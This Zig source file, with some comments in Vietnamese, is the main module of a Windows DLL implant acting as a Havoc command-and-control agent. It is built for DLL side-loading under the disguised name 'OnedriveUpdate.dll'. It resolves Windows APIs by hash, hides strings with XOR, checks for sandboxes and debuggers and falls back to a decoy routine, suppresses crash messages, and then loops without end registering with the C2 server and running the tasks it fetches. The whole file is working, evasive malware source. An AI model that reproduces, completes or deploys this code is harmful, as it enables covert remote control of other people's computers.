const std = @import("std");
const root = @import("src/root.zig");
const resolver = @import("src/resolver.zig");

const common = root.common;
const definitions = root.definitions;
const storage = root.storage;
const evasion = root.evasion;
const core = root.core;
const network = root.network;

const dbg = common.dbg;
const windows = common.windows;

// ===================================================================
// Silent Panic (Giữ nguyên để tránh hiện thông báo khi lỗi)
// ===================================================================
pub fn panic(msg: []const u8, error_return_trace: ?*std.builtin.StackTrace, ret_addr: ?usize) noreturn {
    _ = msg;
    _ = error_return_trace;
    _ = ret_addr;
    const pEP: definitions.KERNEL32.EXIT_PROCESS = @ptrCast(resolver.resolveAPI(definitions.HASHES.H_KERNEL32, definitions.HASHES.H_EXITPROCESS) orelse {
        // Fallback to direct call if resolver fails during panic (unlikely but safe)
        const ExitProcess = struct {
            extern "kernel32" fn ExitProcess(u32) callconv(common.WINAPI) noreturn;
        }.ExitProcess;
        ExitProcess(1);
    });
    pEP(1);
}

var agent_module_base: usize = 0;

//@file:critical

// ===================================================================
// DLL Entry Point
// ===================================================================
//@critical
export fn DllMain(hinst: windows.HANDLE, reason: u32, reserved: ?*anyopaque) callconv(common.WINAPI) i32 {
    _ = reserved;
    if (reason == 1) { // DLL_PROCESS_ATTACH
        agent_module_base = @intFromPtr(hinst);
    }
    return 1;
}

// ===================================================================
// Main Export: Hàm này sẽ được gọi bởi host process
// ===================================================================
//@critical
//@stage: 4
//@note: Main operational logic of the agent
export fn OpenProject() void {
    dbg("Agent OpenProject called.", .{});
    if (agent_module_base == 0) {
        const pGMH: definitions.KERNEL32.GET_MODULE_HANDLE = @ptrCast(resolver.resolveAPI(definitions.HASHES.H_KERNEL32, definitions.HASHES.H_GETMODULEHANDLEW) orelse return);
        var b_name: [32]u16 = undefined;
        const s_name = comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("OnedriveUpdate.dll"), 0x51);
        if (pGMH(storage.crypto.deobf(s_name.len, s_name, 0x51, &b_name))) |h| {
            agent_module_base = @intFromPtr(h);
        }
    }

    dbg("Native Zig Agent initiated (Base: 0x{X})", .{agent_module_base});

    var arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_impl.deinit();
    var arena = arena_impl.allocator();

    // Initialize Havoc reporting (Dynamic ArrayList)
    network.havoc.init_havoc(std.heap.page_allocator);

    // Side-loading DLLs
    const pLL: definitions.KERNEL32.LOAD_LIB = @ptrCast(resolver.resolveAPI(definitions.HASHES.H_KERNEL32, definitions.HASHES.H_LOADLIBRARYW) orelse return);
    var b_dll: [32]u16 = undefined;

    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"), 0x50), 0x50, &b_dll));
    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"), 0x50), 0x50, &b_dll));
    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x50), 0x50, &b_dll));
    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("winhttp.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("winhttp.dll"), 0x50), 0x50, &b_dll));

    // Evasion Workflow
    evasion.behavior.init_app_config();

    if (!evasion.environmental.verify_env()) evasion.behavior.run_decoy_protocol();
    if (!evasion.environmental.preflight()) evasion.behavior.run_decoy_protocol();
    if (!evasion.environmental.checkPebQuick()) evasion.behavior.run_decoy_protocol();
    if (!evasion.environmental.sandbox_check()) evasion.behavior.run_decoy_protocol();
    if (evasion.environmental.is_debugged()) evasion.behavior.run_decoy_protocol();

    // Use a static Agent ID for consistency across restarts
    @memcpy(&network.havoc.registered_agent_id_str, "DEAF");

    // 1. Havoc Handshake (Registration Loop)
    while (true) {
        dbg("Attempting registration with Havoc...", .{});
        const success = network.havoc.registerAgent(arena) catch |err| blk: {
            dbg("Havoc Registration Error: {any}", .{err});
            break :blk false;
        };

        if (success) {
            dbg("REGISTERED!", .{});
            break;
        }

        evasion.behavior.sleep_with_jitter(5000, 10);
    }

    // Tasking Loop
    dbg("Entering Infinite Tasking Loop...", .{});

    while (true) {
        // Clear arena for each iteration
        arena_impl.deinit();
        arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
        arena = arena_impl.allocator();

        // 1. Fetch Tasks
        dbg("Checking for tasks...", .{});
        const tasks = network.client.FetchTask(arena) catch |err| blk: {
            dbg("Network Error during FetchTask: {any}. Retrying...", .{err});
            break :blk null;
        };

        if (tasks) |ts| {
            for (ts) |t| {
                core.tasking.DispatchTask(arena, t);
            }
        } else {
            // dbg("No task received. Waiting for next check-in...", .{});
        }

        // 2. Sleep with Jitter (Python uses 5s in checkin loop but Sleep=1 in metadata)
        // We will use 5s as per the while True loop in agent.py
        evasion.behavior.sleep_with_jitter(5000, 10);
    }
}

pub fn main() void {
    OpenProject();
}
